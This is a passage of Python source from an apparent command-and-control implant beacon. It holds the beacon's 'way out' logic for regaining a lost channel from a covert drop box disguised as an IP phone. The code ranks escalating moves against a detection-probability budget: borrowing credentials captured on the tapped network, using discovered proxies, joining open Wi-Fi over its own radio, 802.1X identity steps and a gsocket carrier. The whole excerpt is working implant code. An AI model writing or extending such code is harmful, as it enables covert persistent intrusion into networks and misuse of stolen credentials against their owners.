    # The verbs that *select* with their argument: which SSID, which
    # captured account, which discovered proxy. The others ignore theirs
    # -- `_exec_egress` does not even pass it on -- and that difference
    # decides what a malformed argument costs. For these, running bare is
    # an attempt on something nothing named, so a recommendation carrying
    # one this beacon cannot read is set aside whole. See
    # `_way_out_recommendation`.
    _EGRESS_SELECTING_VERBS = ("radio", "credential", "proxy")

    # The rung-2 verbs that are **about the tapped network**, and are
    # therefore not available while the radio rung holds a lease. A proxy
    # the host uses sits at an RFC1918 address on the host's segment; the
    # scout's credential and portal are at addresses on it; and discovery
    # re-reads this host's own environment and fires `wpad` lookups out of
    # the system resolver, which is the tapped port's.
    #
    # Refused **by the gate** and not only inside each verb, so the
    # candidate walk moves on and no budget is spent: a refusal the build
    # guarantees must not cost an attempt the quieter rules do not get.
    # Each verb refuses as well, for the operator who types it by hand.
    #
    # `gsocket` is deliberately not here. It is a carrier rather than a
    # path, its child process cannot take the bind at all, and its answer
    # says so -- an operator who starts it while the radio holds a lease
    # is told what they have done rather than refused.
    _EGRESS_TAPPED_VERBS = ("proxy", "rediscover", "credential", "portal")

    # Which class each number is. `_RESCUE_CLASSES` maps the other way,
    # which is the direction the legs record in; this is the direction a
    # rule is read in, built from that same dict so that there is still
    # one list of class names in this file and not two.
    _EGRESS_CLASS_NAMES = {number: name
                           for name, number in _RESCUE_CLASSES.items()}

    def _egress_usable(self, rules: List[dict]) -> List[Tuple[int, dict]]:
        """The rules this build can fire, each with its number in the file.

        Three things are dropped, and the first is a proxy verb on a build
        whose `c2.proxy.mode` is `none`. That mode is an instruction about
        how this implant talks, so each of them refuses it already -- what
        is settled here is that such a rule does not also cost the
        *budget*, since an attempt spent on a refusal the build guarantees
        is an attempt the carrier does not get. The second is `gsocket`
        on a build with no carrier, which the same argument covers: the
        verb refuses it and the budget must not pay for that. The third
        is a rung-2 verb that borrows from the scout, on a build with
        `c2.way_out` off: there is nothing to borrow and every attempt
        would be a refusal that still spent an attempt. Dropped when the
        policy is read rather than skipped on a stuck cycle, because the
        reason then reaches an operator while they still have a
        connection to read it over, and because a stuck cycle on an
        unreachable host is the worst moment to discover that a rule was
        never going to work -- the same call `read_egress_policy` makes
        about a typo.

        The number travels with the rule and is its position in the
        operator's *file*: a dropped rule must not renumber the ones below
        it, or an attempt's log line would name a row they cannot find.
        """
        numbered = list(enumerate(rules, 1))
        for number, rule in numbered:
            self._egress_warn_tap_flags(number, rule)
        kept = []
        for number, rule in numbered:
            verb = rule.get("try")
            if self._proxy_prohibited() and verb in self._EGRESS_PROXY_VERBS:
                logger.warning(
                    "The egress decider will never use rule %d (try: %s): "
                    "this build's c2.proxy.mode is %r, which is an "
                    "instruction to connect directly rather than an absence "
                    "of one, so that verb is refused to the decider and to "
                    "tasking alike", number, verb, self.proxy_mode)
                continue
            if verb == "gsocket" and not self.gsocket_enabled:
                logger.warning(
                    "The egress decider will never use rule %d (try: "
                    "gsocket): this build has no carrier -- "
                    "c2.fallback.gsocket is off -- so every attempt would "
                    "be a refusal that still cost an attempt of the "
                    "budget. The shipped policy carries this rule, and the "
                    "shipped fallback is off: three cycles would have "
                    "spent the whole window before rung 2 crossed",
                    number)
                continue
            if not self._way_out_enabled and verb in self._EGRESS_SCOUT_VERBS:
                logger.warning(
                    "The egress decider will never use rule %d (try: %s): "
                    "that verb borrows what the way-out scout found on the "
                    "tapped port, and c2.way_out is off on this build, so "
                    "every attempt would be a refusal that still cost an "
                    "attempt of the budget", number, verb)
                continue
            if (not self._way_out_enabled
                    and _WAY_OUT_RUNG_OF.get(verb, _WAY_OUT_UNGATED_RUNG)
                    > _WAY_OUT_UNGATED_RUNG):
                # **Kept, and said once.** The three refusals above drop
                # their rule because an attempt would cost the budget;
                # these two -- `radio` and `identity` -- are refused by
                # the *arithmetic* instead, and `_egress_act` walks past
                # a refused rung without spending anything. Measured:
                # `spent` stays 0 over three cycles with both rules in
                # the policy, so there is nothing to protect the budget
                # from and the rule stays where the operator put it.
                #
                # What was missing is the saying. An operator who writes
                # a `radio` rule on a build with `c2.way_out` off got
                # **no line anywhere**, while each of the three
                # neighbouring classes names its rule number -- and
                # `docs/EGRESS_DECIDER.md` sends them to read
                # `docs/WAY_OUT.md` first, which the build did not back
                # up. A rule that can never fire and says nothing is the
                # worst of the three outcomes.
                logger.warning(
                    "The egress decider will never reach rule %d (try: "
                    "%s): that verb is rung %d, and with c2.way_out off "
                    "this build's arithmetic refuses anything above rung "
                    "%d. The rule is kept and costs no attempt of the "
                    "budget -- it simply cannot fire. See docs/WAY_OUT.md",
                    number, verb, _WAY_OUT_RUNG_OF[verb],
                    _WAY_OUT_UNGATED_RUNG)
            kept.append((number, rule))
        return kept

    # ── The way out: one file each way, and fresh or ignored ──
    #
    # The scout is a different process and may write files; this one may
    # not import it. So: the beacon writes `way_out_state.json` while a
    # stuck window is open and removes it when a leg delivers, and reads
    # `way_out_scout.json` when it is fresh. A document older than the
    # scout's publishing interval is ignored, so **a dead scout degrades to
    # today's five lines of evidence rather than to a stale decision** --
    # which is also what makes the model optional at runtime and not only
    # in the plan.
    #
    # **Nothing here raises.** All of it runs on the beacon thread inside a
    # loop with no guard of its own, and a read-only `/opt` or a full disk
    # must cost the implant nothing: the beacon is the access.

    def _way_out_path(self, name: str) -> str:
        return os.path.join(self._way_out_state_dir, name)

    def _way_out_publish_state(self) -> None:
        """Say that a stuck window is open, and on what evidence.

        One of the artefacts this project puts on the implant's disk, and
        they are a cost rather than a detail: the beacon keeps no task
        queue and writes nothing but persistence artefacts. This one is a
        line of JSON, it names no address, no zone and no key, and it is
        removed when a leg delivers. The beacon writes three more -- the
        trail, rung 4's request and rung 3's displaced-route record --
        and `dhclient` writes the lease; the scout writes two.
        `docs/WAY_OUT.md` has the table.
        """
        if not self._way_out_state_dir:
            return
        existing = self._way_out_read(_WAY_OUT_STATE_NAME,
                                      _WAY_OUT_STATE_VERSION) or {}
        # The budget is "per stuck window", and the window is this file --
        # which outlives the process. `_egress_spent` started at 0 on
        # every `Restart=always`, so the one bound on an implant acting
        # with nobody watching refilled on each restart. Adopted upward
        # only: a window cannot un-spend what it spent.
        spent = existing.get("spent")
        if isinstance(spent, int) and not isinstance(spent, bool):
            self._egress_spent = max(self._egress_spent, spent)
        self._way_out_write(_WAY_OUT_STATE_NAME, {
            "version": _WAY_OUT_STATE_VERSION,
            # When this window opened, kept across cycles so the scout
            # reads one timestamp rather than inferring it from a count.
            "opened": existing.get("opened") or time.time(),
            # When this was last written, which is how the scout tells a
            # week-long outage from a beacon that died with its window
            # file still on the disk. Without it a dead beacon left the
            # scout capturing and scanning the radio for ever.
            "touched": time.time(),
            "stuck_cycles": self._stuck_cycles,
            "hours_dark": self._way_out_hours_dark(),
            "evidence": self._egress_state(),
            "spent": self._egress_spent,
            "budget": self._egress_budget,
        })

    def _way_out_record_attempt(self, attempt: dict) -> None:
        """Record one attempt: on the trail, and spend it in the window.

        **The trail is written here**, and it was the scout's. The scout
        copied new lines from the window's file on its own publishing
        clock, which lost every attempt made in the last interval of a
        window -- a leg delivering removes that file, and on a recovered
        implant the lost line is the attempt that *worked* -- and
        duplicated what it had already copied when its unit restarted.
        This process is the only one that knows an attempt was made, it is
        already writing in that directory, and the trail is append-only,
        so a restart of either side is harmless.

        **The window's file keeps the count and not the attempts.** It
        carried a growing list of every entry as well, which nothing read
        -- the scout takes `evidence` and the model takes the same -- and
        which the whole file is rewritten with on every attempt. There is
        no upper bound on `budget`, so an operator who wrote a large one
        had a file that grew by a full attempt record, rewritten each
        time, for the length of the outage. `spent` is what a restarted
        beacon needs from it; the trail beside it is the record.

        Raises nothing. A trail that cannot be written costs the record
        and not the attempt: the attempt is in this beacon's log either
        way.
        """
        if not self._way_out_state_dir:
            return
        entry = dict(attempt)
        entry.setdefault("at", time.time())
        state = self._way_out_read(_WAY_OUT_STATE_NAME,
                                   _WAY_OUT_STATE_VERSION)
        if state is not None:
            entry.setdefault("window", state.get("opened"))
            state["spent"] = self._egress_spent
            self._way_out_write(_WAY_OUT_STATE_NAME, state)
        self._way_out_append_trail(entry)

    def _way_out_append_trail(self, entry: dict) -> None:
        """One line onto the append-only trail. Raises nothing.

        Opened `O_APPEND` and `O_NOFOLLOW` at 0600: a link planted at
        this name would have the root beacon appending wherever it
        pointed. The scout had a writer for this file once and the
        shape was different -- scratch-and-replace, which `handoff.py`
        still says is gone and why -- so this is the only reader of that
        flag in the feature, and no sibling to cite.
        """
        path = self._way_out_path(_WAY_OUT_TRAIL_NAME)
        try:
            # **The directory first**, because this append can be the
            # first write of a device's life: `start()` runs
            # `_way_out_sweep_radio` before any document is written, and
            # that sweep's line is the record of whether an earlier run
            # left the radio rung up. Without this the open hit `ENOENT`,
            # the outer handler logged "could not be appended to", and
            # the line was gone -- so the one start where the trail
            # matters most was the one start it could not be written on.
            # Reproduced.
            #
            # `repair_mode=False`: see the helper. A loose mode on this
            # directory is refused below rather than quietly fixed,
            # because an append-only file in a directory a stranger
            # could write may already have been swapped.
            self._way_out_ensure_dir(os.path.dirname(path),
                                     repair_mode=False)
            # **`O_RDWR` and not `O_WRONLY`**, so the one-byte tail read
            # below can happen. `O_APPEND` is what makes this
            # append-only -- every write goes to the end whatever the
            # file offset says -- and that is unchanged; the read is the
            # only thing the extra bit buys. It was `O_WRONLY`, and
            # `os.pread` then failed with `EBADF` into an `except
            # OSError: pass`, so the torn-line guard below was dead and
            # said nothing about being dead. A silent `except` around
            # the check that a guard depends on is how the guard became
            # decoration.
            flags = (os.O_RDWR | os.O_CREAT | os.O_APPEND
                     | getattr(os, "O_NOFOLLOW", 0))
            descriptor = os.open(path, flags, 0o600)
            try:
                # **Whose file this is, like every other writer here.**
                # `O_NOFOLLOW` refuses a *symlink* at this name and
                # nothing else, so a plain file a local user owns was
                # appended to by the root beacon -- and the trail is the
                # one artefact this design means to outlive an outage
                # and the thing an operator reads after a burned
                # deployment. Its five siblings all apply this test;
                # this was the one that did not, and it had no sibling
                # to cite because the scout's old writer for this name
                # was scratch-and-replace. Read from the descriptor
                # already open, so there is nothing to race against.
                # `owner`, not `stat`: this file imports the `stat`
                # module at the top and five sibling methods read it, so
                # binding that name here shadowed it for the rest of
                # this scope.
                owner = os.fstat(descriptor)
                # **And the directory**, which `handoff.ours` looks at
                # and this did not: a stranger who can write the state
                # directory can replace the file whatever its own mode
                # says, so a file test alone is half the question. Five
                # siblings ask both; the commit that added this one
                # called it "the trail's missing ownership test" and
                # gave it one of the two.
                try:
                    where = os.stat(self._way_out_state_dir)
                except OSError:
                    where = None
                if (owner.st_uid != os.geteuid() or owner.st_mode & 0o022
                        or where is None or where.st_uid != os.geteuid()
                        or where.st_mode & 0o022):
                    logger.warning(
                        "way out: the trail %s, or the directory holding "
                        "it, is not this euid's to write or is writable by "
                        "others (file uid %d mode %#o), so nothing is "
                        "appended: a trail somebody else can write is not "
                        "evidence of anything",
                        path, owner.st_uid, owner.st_mode & 0o777)
                    return      # the `finally` below closes it
                line = (json.dumps(entry, sort_keys=True, default=str)
                        + "\n").encode("utf-8")
                # **And a line never continues somebody else's torn
                # one.** A short write leaves bytes with no newline, and
                # the next append used to continue on them: one line
                # that is two half-entries and parses as neither -- and
                # the entry that gets swallowed is the *new* one, which
                # on the last append of a burned deployment is
                # `event: rollback`, the line this design means to
                # outlive the outage.
                #
                # So the tail is inspected first and this entry starts
                # on a fresh line either way. The torn fragment stays,
                # as its own unparseable line: that is honest evidence
                # that something was lost, and it is strictly better
                # than truncating, which cannot be done safely while
                # another process may have appended since (measured:
                # eight concurrent appenders interleave not at all under
                # `O_APPEND`, so a truncation computed from a stale size
                # would destroy a line that is not ours).
                # **The size now, not the one `fstat` saw.** `owner`
                # is read for the ownership check above, and under a
                # concurrent appender `owner.st_size - 1` is a stale
                # offset: measured, the pread then read a byte from the
                # middle of a file another process had already
                # completed, so the guard warned about a torn line that
                # was not there and inserted a blank one. `O_APPEND`
                # ignores the offset for *writes*, so seeking is free of
                # consequence here.
                size = os.lseek(descriptor, 0, os.SEEK_END)
                if size:
                    try:
                        tail = os.pread(descriptor, 1, size - 1)
                    except OSError as exc:
                        # **Said, not swallowed.** This `except` held a
                        # bare `pass` and the descriptor was `O_WRONLY`,
                        # so the guard below never ran on any platform
                        # and nothing recorded that it had not.
                        logger.warning(
                            "way out: the trail %s could not be read back "
                            "to check it ends on a whole line (%s), so this "
                            "entry starts on a new line to be safe",
                            path, exc)
                        # **`b""` and not `b"\n"`.** Assuming a newline
                        # means assuming the file is whole, so the entry
                        # continues a fragment if there is one -- and
                        # the lines above say the entry that gets
                        # swallowed is the *new* one, which on the last
                        # append of a burned deployment is
                        # `event: rollback`. The other way costs at
                        # worst one blank line. And the reachable cause
                        # of a pread failure on an `O_RDWR` descriptor
                        # is `EIO`: the failing storage that produced
                        # the torn line in the first place.
                        tail = b""
                    if tail != b"\n":
                        logger.warning(
                            "way out: the trail %s ends mid-line, so a "
                            "previous append did not finish; this entry "
                            "starts on a new line and that fragment is "
                            "left as evidence", path)
                        line = b"\n" + line
                written = 0
                try:
                    while written < len(line):
                        step = os.write(descriptor, line[written:])
                        if not step:
                            logger.warning(
                                "way out: the trail %s took %d of %d bytes "
                                "and then nothing, so the last line is "
                                "incomplete; the next append will start a "
                                "new one",
                                path, written, len(line))
                            break
                        written += step
                except OSError as exc:
                    # **The branch a real `ENOSPC` takes.** Measured on
                    # a real 64 KiB tmpfs: `write()` returns the **short
                    # count** when it could write some of the buffer and
                    # raises only when it could write nothing -- so a
                    # full disk is a short return, which the loop above
                    # handles by advancing `written`, followed by
                    # `ENOSPC` on the next call, which lands here. The
                    # `if not step:` branch above therefore never fires
                    # for a full disk, and before this `except` existed
                    # the outer handler said "could not be appended to"
                    # over the bytes that had been.
                    #
                    # Two earlier versions of this comment said
                    # `os.write` "writes what fits and raises" in one
                    # call. It does not, and this file's own test fake
                    # had it right while the prose had it wrong.
                    logger.warning(
                        "way out: the trail %s took %d of %d bytes before "
                        "the write failed (%s), so the last line is "
                        "incomplete; the next append will start a new one",
                        path, written, len(line), exc)
            finally:
                os.close(descriptor)
        except Exception as exc:
            logger.warning(
                "way out: the trail %s could not be appended to (%s); the "
                "attempt is in this beacon's log and nowhere else", path, exc)

    def _way_out_remove(self, name: str) -> None:
        """Remove one of the handoff's files. Raises nothing.

        **And any half-written copy of it**, which `handoff.remove` was
        given and this sibling was not: `_way_out_write` writes to
        `.<name>.XXXXXX` beside the target and renames, and it unlinks
        its own scratch on an exception but not on the `SIGKILL` that is
        the ordinary way a drop box stops. So a killed write left a file
        holding the whole record under a name nothing removed -- and for
        `way_out_radio.route` that is a record of what this rung put in
        an operator's policy table, on the disk of a device built to
        look like an IP phone.
        """
        if not self._way_out_state_dir:
            return
        try:
            os.unlink(self._way_out_path(name))
        except OSError:
            pass
        scratch = "." + name + "."
        try:
            leftovers = os.listdir(self._way_out_state_dir)
        except OSError:
            return
        for found in leftovers:
            if found.startswith(scratch):
                try:
                    os.unlink(os.path.join(self._way_out_state_dir, found))
                except OSError:
                    pass

    def _way_out_clear_state(self) -> None:
        """Remove the state file: this window is over. Raises nothing."""
        if not self._way_out_state_dir:
            return
        try:
            os.unlink(self._way_out_path(_WAY_OUT_STATE_NAME))
        except OSError:
            pass

    def _way_out_document(self) -> Optional[dict]:
        """The scout's document, if there is a fresh one. Raises nothing.

        **Fresh means a window on both sides.** Older than
        `document_max_age_seconds` is a dead or stopped scout; *newer than
        now* is a clock that jumped, and a document from the future would
        otherwise be eternally fresh -- which would turn the one rule that
        makes a dead scout harmless into the one that makes a stale
        decision permanent.
        """
        document = self._way_out_read(_WAY_OUT_DOCUMENT_NAME,
                                      _WAY_OUT_DOCUMENT_VERSION)
        if document is None:
            return None
        published = self._way_out_stamp(document.get("published"))
        if published is None:
            return None
        age = time.time() - published
        if age < 0 or age > self._way_out["document_max_age_seconds"]:
            return None
        return document

    @staticmethod
    def _way_out_stamp(value) -> Optional[float]:
        """A usable epoch seconds out of a handoff file, or None.

        One reader, because three fields of three files are compared
        against the clock -- the document's `published`, the window's
        `opened`, the borrow file's `written` -- and each was checked by
        *type* and then converted by *value*. A JSON number has no
        bound, so `float(10 ** 400)` raises `OverflowError` on a path
        outside the `try` `_egress_act` wraps `_exec_egress` in, and
        `_beacon_loop` calls `_way_out_absorb_flags` bare under a comment
        that says neither can raise. The implant went dark with
        `_running` still true: round 13's Critical, through the field
        that is read first on every document read.

        **And `NaN`, which is worse than a raise.** Every comparison
        against it is False, so a document from three weeks ago passed
        both the stale and the future test and was fresh for ever --
        which is exactly what `_way_out_document` says would "turn the
        one rule that makes a dead scout harmless into the one that
        makes a stale decision permanent" -- and a previous outage's
        captured password passed `written < opened` and became
        borrowable, which is the case round 3 built that guard for.
        Infinities go the same way: they are not a time.

        `scout.py` carries a copy of this, for the reason `_radio_lease`
        gives about every copy here: neither file may import the other.
        """
        if not isinstance(value, (int, float)) or isinstance(value, bool):
            return None
        try:
            number = float(value)
        except (TypeError, ValueError, OverflowError):
            return None
        if number != number or number in (float("inf"), float("-inf")):
            return None
        return number

    def _way_out_absorb_flags(self) -> None:
        """OR the tap's two flags into this cycle's rescue record.

        This is what makes `dot1x_seen` and `portal_answered` live. They
        were in the record's format and rendered by the team server and
        nothing set them, because no 802.1X sensing and no captive-portal
        detection existed here; the scout does both, and this is where its
        finding becomes a bit the panel shows and a name a rule may match.

        **Only the tap's two.** `proxy_found` and `dns_answered` are
        findings of a *leg* -- a proxy that refused this implant, a
        resolver that answered it -- so absorbing them from a document
        would let the scout claim something no leg had tried.
        """
        document = self._way_out_document()
        if document is None:
            return
        tap = document.get("tap")
        if not isinstance(tap, dict):
            return
        names = tap.get("flags")
        if not isinstance(names, list):
            return
        for name in names:
            bit = _WAY_OUT_TAP_FLAGS.get(name) if isinstance(name, str) \
                else None
            if bit is not None:
                self._rescue_flags |= bit

    def _way_out_recommendation(self, state: dict) -> Optional[dict]:
        """The scout's recommendation for *this* evidence, or None.

        Matched against the evidence it was made for, and not merely
        fresh: the scout publishes on its own clock, so a document written
        one cycle ago describes the legs as they were then. A
        recommendation for other evidence is set aside out loud -- it is
        the one case where the operator wants to know the model answered
        and was not used.

        **An estimate is dropped on a build whose model is off**, and the
        recommendation itself is kept. `_way_out_keeps_a_ladder` -- the
        check that refuses a configuration where a loud rung is available
        at base points -- widens its bar by the clamp span only when this
        build's `c2.way_out.model.enabled` is true, so with the model off
        it accepts coefficients and thresholds that an estimate *would*
        open the radio rung with at ten minutes dark. The two units read
        the same file at their own start times and nothing makes them
        agree: `raccoon-beacon.service` is `Restart=always`, the scout's
        is `Restart=on-failure`, and the page's own management commands
        restart neither. So the beacon decides what it may honour from
        its own block, rather than trusting a second process to have been
        restarted.
        """
        document = self._way_out_document()
        if document is None:
            return None
        advice = document.get("recommendation")
        if not isinstance(advice, dict):
            return None
        verb = advice.get("verb")
        if not isinstance(verb, str) or verb not in EGRESS_VERBS:
            logger.warning(
                "way out: the scout recommended %r, which is not one of the "
                "verbs a decision may name (%s), so the policy decides this "
                "cycle", verb, ", ".join(EGRESS_VERBS))
            return None
        if document.get("evidence") != state:
            logger.warning(
                "way out: the scout's recommendation (`egress %s`) was made "
                "for other evidence than this cycle's, so the policy decides "
                "instead", verb)
            return None
        argument = advice.get("argument")
        if argument is not None and not isinstance(argument, str):
            # Checked **here**, beside `verb`, because this is where the
            # other process's JSON enters: `_egress_task` calls `.strip()`
            # on it and runs outside the `try` that `_egress_act` wraps
            # `_exec_egress` in, so a truthy non-string raised
            # `AttributeError` out of `_beacon_loop` -- a bare thread
            # target with no guard -- and cost the implant its loop on the
            # one cycle this whole feature exists for. The in-tree scout
            # coerces this field, so it takes a document from a
            # differently-built unit or a hand-written one; which is the
            # same reachability `tap` and `credentials` were shape-checked
            # for, and those two answer with a decline where this one
            # raised.
            #
            # **And the whole recommendation goes**, not just the
            # argument, when the verb is one that *selects* with it. The
            # first fix dropped the argument and kept the verb -- which
            # threw away the one fact that let the decline refuse for
            # nothing, and turned a cycle that would have cost no budget
            # into an attempt on a target nothing had named: `credential`
            # borrowing entry 1 because `7` was a JSON number, `radio`
            # associating with the first open SSID because an object was
            # sent instead of a name. A malformed `verb` falls back to the
            # policy and so does this.
            if verb in self._EGRESS_SELECTING_VERBS:
                logger.warning(
                    "way out: the scout's recommendation (`egress %s`) "
                    "carries an argument of %r, which is not a string, and "
                    "this verb selects with its argument -- so the "
                    "recommendation is set aside whole and the policy "
                    "decides this cycle. Running it bare would be an "
                    "attempt on something nothing named", verb, argument)
                return None
            advice = dict(advice)
            advice.pop("argument")
            logger.warning(
                "way out: the scout's recommendation (`egress %s`) carries "
                "an argument of %r, which is not a string, so the verb will "
                "run with none -- this one ignores its argument anyway. A "
                "document this beacon can read and only half trust is a "
                "document from another build or another hand",
                verb, argument)
        if advice.get("p_success") is not None and not (
                (self._way_out.get("model") or {}).get("enabled") is True):
            advice = dict(advice)
            estimate = advice.pop("p_success")
            logger.warning(
                "way out: the scout's recommendation (`egress %s`) carries "
                "an estimate of %r and this build's c2.way_out.model is "
                "off, so the estimate is dropped and the table's own prior "
                "prices the rung. The recommendation itself still stands: "
                "the two processes read the same file at their own start "
                "times, and the configuration this beacon accepted was "
                "accepted on the promise that no estimate could arrive",
                verb, estimate)
        return advice

    # ── The ladder, which is arithmetic and not a policy line ──
    #
    # `points * p_success > risk_coefficient * p_detect`, the inequality
    # `gate.py:361-363` uses, with the two terms that move on a dark
    # implant:
    #
    #   * **`points` grows with time dark.** `points` is the value of what
    #     the action unlocks, and that value is not constant: a channel
    #     restored in the first hour is worth a check-in, and one restored
    #     after a week is the difference between an operation and a dead
    #     device in a rack. This is the human's stated appetite -- dark is
    #     useless -- as a number rather than as a rule that fires.
    #   * **`p_detect` moves with the evidence.** `dot1x_seen` raises the
    #     identity rung's; `portal_answered` lowers the borrow rung's.
    #
    # With `points` fixed and the priors in the table, the inequality would
    # be a *constant per rung*, decided when the table was authored: either
    # high enough that the loudest rung always passes, in which case the
    # gate orders nothing, or low enough that it never fires. The server's
    # moving term -- `effective_p_detect`, which climbs with a campaign's
    # detection count -- has no analogue here.
    #
    # **Both paths go through this.** The policy evaluator and the scout's
    # recommendation alike; a gate only the model honoured would have left
    # the no-model fallback reaching the loud rungs ungated.

    def _way_out_points(self) -> int:
        """The value of a restored channel, at this much time dark.

        Floored to whole hours: the curve is a statement about how long
        this implant has been useless, and half an hour is not an hour.

        **Bounded by the cycle count as well, and that is not belt and
        braces.** Time dark is `stuck_cycles * interval`, and `interval`
        has a floor but no ceiling and is settable from the config *and*
        by the `sleep` task verb -- so `beacon_interval_seconds: 86400`
        made two stuck cycles read as 48 hours and handed the irreversible
        rung the first cycle the decider may act. "A rescue that starts
        loud" is a named anti-goal of this design, and the operator must
        not be able to buy one with a number in a file. So a cycle is
        worth at most one step of the curve, whatever the clock says: the
        ladder needs elapsed time *and* repeated failure.
        """
        hours = min(int(self._way_out_hours_dark()), int(self._stuck_cycles))
        return min(int(self._way_out["points_max"]),
                   int(_WAY_OUT_ROWS[_WAY_OUT_ROW_OF[2]][0])
                   + int(self._way_out["points_per_hour"]) * hours)

    def _way_out_clamp(self, prior: float, proposed) -> float:
        """Bound an advisory probability to +-0.2 around the prior.

        A copy of `safety.clamp_llm_adjustment`, for the reason the rows
        above are copies. A proposal that is not a **number** is
        discarded in favour of the prior, which is the same stance
        `read_egress_policy` takes toward a rule it cannot read: a
        string, a list, None, and NaN all leave the prior standing.

        `+-inf` is **clamped, not discarded**, and that is the point of
        a clamp rather than an oversight -- `json.loads` accepts
        `Infinity` by default, so a model can propose it. It lands on
        `prior +- 0.2`, which is exactly where `0.99` and `0.01` land:
        the most favourable number the model can name buys it no more
        than the span already allows. Discarding it instead would make
        `Infinity` *weaker* than `0.99`, which is a difference nothing
        here wants to depend on. This sentence said "finite" while the
        arithmetic always clamped; the word, not the behaviour, was the
        error.
        """
        try:
            value = float(proposed)
        except (TypeError, ValueError, OverflowError):
            # `OverflowError` because a JSON integer has no bound and
            # `float(10**400)` raises it -- neither of the other two --
            # on a path outside the `try` that `_egress_act` wraps
            # `_exec_egress` in, which is the beacon's own loop. The same
            # species as the argument that raised there two rounds ago,
            # through the sibling field of the same document.
            return prior
        if value != value:          # NaN, without importing math
            return prior
        value = max(prior - _WAY_OUT_CLAMP_SPAN,
                    min(prior + _WAY_OUT_CLAMP_SPAN, value))
        return max(_WAY_OUT_P_MIN, min(_WAY_OUT_P_MAX, value))

    def _way_out_allows(self, verb: str, p_success=None) -> Tuple[bool, dict]:
        """Whether this rung may be taken now, and the numbers behind it.

        The numbers come back whatever the answer, because they are what
        the trail carries: a decision nobody can reconstruct is worse than
        a policy, since the policy at least names the rule that matched.

        Never raises: this is consulted on the beacon thread inside a loop
        with no guard of its own.
        """
        rung = _WAY_OUT_RUNG_OF.get(verb)
        if rung is None:
            # A verb with no price. Refused rather than allowed, which is
            # the only safe default: the alternative is an unpriced move on
            # a device nobody can reach.
            return False, {"rung": 0, "row": "", "allowed": False,
                           "why": "`egress %s` has no rung, so nothing "
                                  "prices it and it is refused" % verb}
        if not self._way_out_enabled:
            if rung <= _WAY_OUT_UNGATED_RUNG:
                # Exactly today's behaviour: the three verbs the decider
                # has always had, ordered by the operator's policy and
                # bounded by its budget.
                return True, {"rung": rung, "row": "", "allowed": True,
                              "why": "rung %d, which this build has always "
                                     "allowed its decider" % rung}
            return False, {
                "rung": rung, "row": _WAY_OUT_ROW_OF[rung], "allowed": False,
                "why": "rung %d needs the arithmetic that prices it, and "
                       "c2.way_out is off on this build, so it is refused "
                       "rather than taken unpriced" % rung}

        if verb in self._EGRESS_TAPPED_VERBS and self._way_out_source:
            # Not an arithmetic refusal: the rung has crossed and the
            # move is simply about a network this implant has left. Round
            # six closed this for `credential` and `portal` inside
            # `_egress_borrow`; `proxy` and `rediscover` reached around
            # it, which is the same defect through the third door.
            return False, {
                "rung": rung, "row": _WAY_OUT_ROW_OF[rung], "allowed": False,
                "blocked_by": "the radio rung's lease",
                "why": "rung %d's `egress %s` is about the tapped network, "
                       "and this implant is on its own radio at %s -- a "
                       "proxy, a credential or a portal there is at an "
                       "address that is not on this path"
                       % (rung, verb, self._way_out_source)}

        row = _WAY_OUT_ROW_OF[rung]
        _, prior_success, prior_detect = _WAY_OUT_ROWS[row]
        points = self._way_out_points()
        detect = self._way_out_detect(rung, prior_detect)
        success = (self._way_out_clamp(prior_success, p_success)
                   if p_success is not None else prior_success)
        coefficient = float(self._way_out["risk_coefficient"])
        threshold = float(self._way_out["ev_threshold"])
        ev = points * success - coefficient * detect
        ev_prior = points * prior_success - coefficient * detect
        allowed = ev > threshold
        # **And the ladder is an order, not only a price.** The page prints
        # that promise in bold -- "a louder rung may never become
        # available before a quieter one" -- and a model's `p_success`
        # broke it: clamped to the prior + 0.2, an estimate of 0.99 on
        # `identity` moved rung 4's crossing from hour 7 to hour **4**,
        # while rung 3 stayed at hour 5 on the table. So the implant could
        # be talked into the one irreversible move before it had ever been
        # allowed to try its own radio. The clamp bounds the probability;
        # it was never going to bound the ordering, because it is applied
        # only to the verb that was named.
        #
        # Checked against each quieter rung's **own prior**, so this is
        # structural: whatever a model proposes, and whatever the operator
        # has configured, rung n waits for rung n-1 to have crossed on the
        # table. The evidence modifiers are kept, because they move a rung
        # in the direction the reader already consented to and the reader
        # cannot invert them.
        blocked = self._way_out_out_of_order(rung, points, coefficient,
                                             threshold) if allowed else ""
        if blocked:
            allowed = False
        numbers = {
            "rung": rung,
            "row": row,
            "hours_dark": round(self._way_out_hours_dark(), 2),
            "points": points,
            "p_success": success,
            "p_success_prior": prior_success,
            "p_detect": detect,
            "p_detect_prior": prior_detect,
            "risk_coefficient": coefficient,
            "threshold": threshold,
            "ev": ev,
            "ev_prior": ev_prior,
            "allowed": allowed,
            "blocked_by": blocked,
            # Marked the way `override_decisive` marks it on the server, so
            # the trail says which decisions rested on a model's estimate
            # rather than on the table.
            "override_decisive": allowed and not ev_prior > threshold,
        }
        numbers["why"] = (
            "rung %d (%s): %d points * %.2f p_success = %.1f against %.0f * "
            "%.2f p_detect = %.1f, so EV %.1f %s threshold %.1f"
            % (rung, row, points, success, points * success, coefficient,
               detect, coefficient * detect, ev,
               "exceeds" if allowed else "does not exceed", threshold))
        if blocked:
            numbers["why"] += (
                ", which it does -- but %s has not crossed yet, and a "
                "louder rung may not be taken before a quieter one" % blocked)
        return allowed, numbers

    def _way_out_out_of_order(self, rung: int, points: int,
                              coefficient: float, threshold: float) -> str:
        """The quieter rung that has not crossed yet, or "" if all have.

        Each on its **own prior**, never on a proposed `p_success`: the
        question is whether the curve has reached the quieter rung, and a
        model's estimate about one verb says nothing about another.

        The comparison is strict, as the gate's own is: a quieter rung
        sitting exactly on the threshold has not crossed. That matters at
        the top of the curve, where rung 4's EV overtakes rung 3's --
        their `p_success` is 0.5 against 0.4, so they cross at 99 points
        and the cap is 100 -- which is also the sharpest reason the order
        is enforced here rather than left to the numbers.

        The evidence modifier is applied, because "has it become
        available" includes the evidence -- though with the shipped
        numbers, and with every configuration the reader accepts, it
        cannot change the answer: the only modifier on a quieter rung is
        `portal_detect`, which may only *lower* rung 2's detection and so
        only moves its crossing earlier than a floor that is already
        below the rung being asked about. A mutation check recorded that
        survivor rather than engineering a contrived configuration for
        it; the modified value is kept because it is the one that means
        what this reads as.
        """
        for lower in sorted(_WAY_OUT_ROW_OF):
            if lower >= rung:
                break
            row = _WAY_OUT_ROW_OF[lower]
            _, success, prior_detect = _WAY_OUT_ROWS[row]
            detect = self._way_out_detect(lower, prior_detect)
            if not points * success - coefficient * detect > threshold:
                return row
        return ""

    def _way_out_detect(self, rung: int, prior: float) -> float:
